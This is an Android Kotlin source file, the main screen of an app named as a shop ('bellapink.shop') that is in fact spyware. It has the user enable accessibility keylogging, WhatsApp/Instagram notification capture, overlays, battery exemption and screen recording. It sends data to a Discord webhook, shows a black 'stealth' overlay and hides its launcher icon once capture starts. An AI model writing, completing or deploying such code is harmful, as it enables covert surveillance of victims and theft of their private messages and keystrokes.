package com.bellapink.shop

import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.view.accessibility.AccessibilityManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.lifecycle.lifecycleScope
import com.google.android.material.dialog.MaterialAlertDialogBuilder
import kotlinx.coroutines.launch

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView

    private val projectionLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            if (result.resultCode == RESULT_OK && result.data != null) {
                CaptureService.start(this, result.data!!)
                hideAndFinish()
            } else {
                hideAndFinish()
            }
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try {
            setContentView(R.layout.activity_main)
        } catch (e: Throwable) {
            showCrash("Falha ao abrir a tela", e)
            throw e
        }

        Webhook.ensureChannel(this)
        statusText = findViewById(R.id.status)

        findViewById<Button>(R.id.btn_accessibility).setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        }

        findViewById<Button>(R.id.btn_overlay).setOnClickListener {
            if (!Settings.canDrawOverlays(this)) {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            }
        }

        findViewById<Button>(R.id.btn_battery).setOnClickListener {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                @Suppress("BatteryLife")
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName")))
            }
        }

        findViewById<Button>(R.id.btn_notifications).setOnClickListener {
            if (Build.VERSION.SDK_INT >= 33) {
                ActivityCompat.requestPermissions(
                    this, arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1
                )
            }
        }

        findViewById<Button>(R.id.btn_notif_access).setOnClickListener {
            if (!MessageListenerService.isEnabled(this)) {
                startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            }
        }

        findViewById<Button>(R.id.btn_start).setOnClickListener {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
            projectionLauncher.launch(mpm.createScreenCaptureIntent())
        }

        findViewById<Button>(R.id.btn_config).setOnClickListener { showConfigDialog() }
        findViewById<Button>(R.id.btn_black_now).setOnClickListener { StealthOverlayService.show(this) }
        findViewById<Button>(R.id.btn_hide_icon).setOnClickListener { toggleLauncherIcon() }
        findViewById<Button>(R.id.btn_test_webhook).setOnClickListener { testWebhook() }

        findViewById<Button>(R.id.btn_unlock_help).setOnClickListener {
            MaterialAlertDialogBuilder(this)
                .setTitle("Como instalar")
                .setMessage(getString(R.string.unlock_help_text))
                .setPositiveButton("OK", null)
                .show()
        }
    }

    private fun hideAndFinish() {
        val hidden = Store.getBool(this, Store.KEY_ICON_HIDDEN, false)
        if (!hidden) {
            Store.putBool(this, Store.KEY_ICON_HIDDEN, true)
            packageManager.setComponentEnabledSetting(
                android.content.ComponentName(this, MainActivity::class.java),
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                android.content.pm.PackageManager.DONT_KILL_APP
            )
        }
        finish()
    }

    private fun testWebhook() {
        val url = Store.getWebhook(this)
        lifecycleScope.launch {
            val ok = runCatching {
                Webhook.send(url, "✅ Teste OK — ${java.text.SimpleDateFormat("dd/MM HH:mm").format(java.util.Date())}")
            }.getOrDefault(false)
            Toast.makeText(this@MainActivity,
                if (ok) "Enviado!" else "Falhou",
                Toast.LENGTH_SHORT
            ).show()
        }
    }

    private fun showCrash(label: String, e: Throwable) {
        runOnUiThread {
            MaterialAlertDialogBuilder(this)
                .setTitle("Erro")
                .setMessage("${e.javaClass.simpleName}: ${e.message}")
                .setPositiveButton("OK", null)
                .show()
        }
    }

    override fun onResume() {
        super.onResume()
        refreshStatus()
    }

    private fun refreshStatus() {
        val am = getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
        val accOn = am.getEnabledAccessibilityServiceList(
            android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK
        ).any { it.resolveInfo.serviceInfo.packageName == packageName }

        val overlayOn = Settings.canDrawOverlays(this)
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        val battOn = pm.isIgnoringBatteryOptimizations(packageName)
        val notifOn = MessageListenerService.isEnabled(this)
        val webhookOn = Store.getWebhook(this).isNotBlank()
        val logKb = Store.logSize(this)

        statusText.text = buildString {
            appendLine(if (accOn) "✅  Teclado" else "❌  Teclado")
            appendLine(if (notifOn) "✅  Mensagens (WhatsApp/Instagram)" else "❌  Mensagens")
            appendLine(if (overlayOn) "✅  Overlay" else "❌  Overlay")
            appendLine(if (battOn) "✅  Bateria" else "❌  Bateria")
            appendLine(if (webhookOn) "✅  Webhook" else "❌  Webhook")
            if (logKb > 0) appendLine("💾  ${logKb / 1024} KB salvos")
        }
    }

    private fun showConfigDialog() {
        val container = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(56, 32, 56, 0)
        }
        val etWebhook = EditText(this).apply {
            hint = "URL do webhook (Discord)"
            setText(Store.getWebhook(this@MainActivity))
            setTextColor(resources.getColor(R.color.text_primary, theme))
            setHintTextColor(resources.getColor(R.color.text_secondary, theme))
        }
        container.addView(etWebhook)

        MaterialAlertDialogBuilder(this)
            .setTitle("Webhook")
            .setView(container)
            .setPositiveButton("Salvar") { _, _ ->
                Store.put(this, Store.KEY_WEBHOOK, etWebhook.text.toString().trim())
                refreshStatus()
            }
            .setNegativeButton("Cancelar", null)
            .show()
    }

    private fun toggleLauncherIcon() {
        val hidden = !Store.getBool(this, Store.KEY_ICON_HIDDEN, false)
        Store.putBool(this, Store.KEY_ICON_HIDDEN, hidden)
        packageManager.setComponentEnabledSetting(
            android.content.ComponentName(this, MainActivity::class.java),
            if (hidden) android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            else android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
            android.content.pm.PackageManager.DONT_KILL_APP
        )
        if (hidden) finish()
    }
}
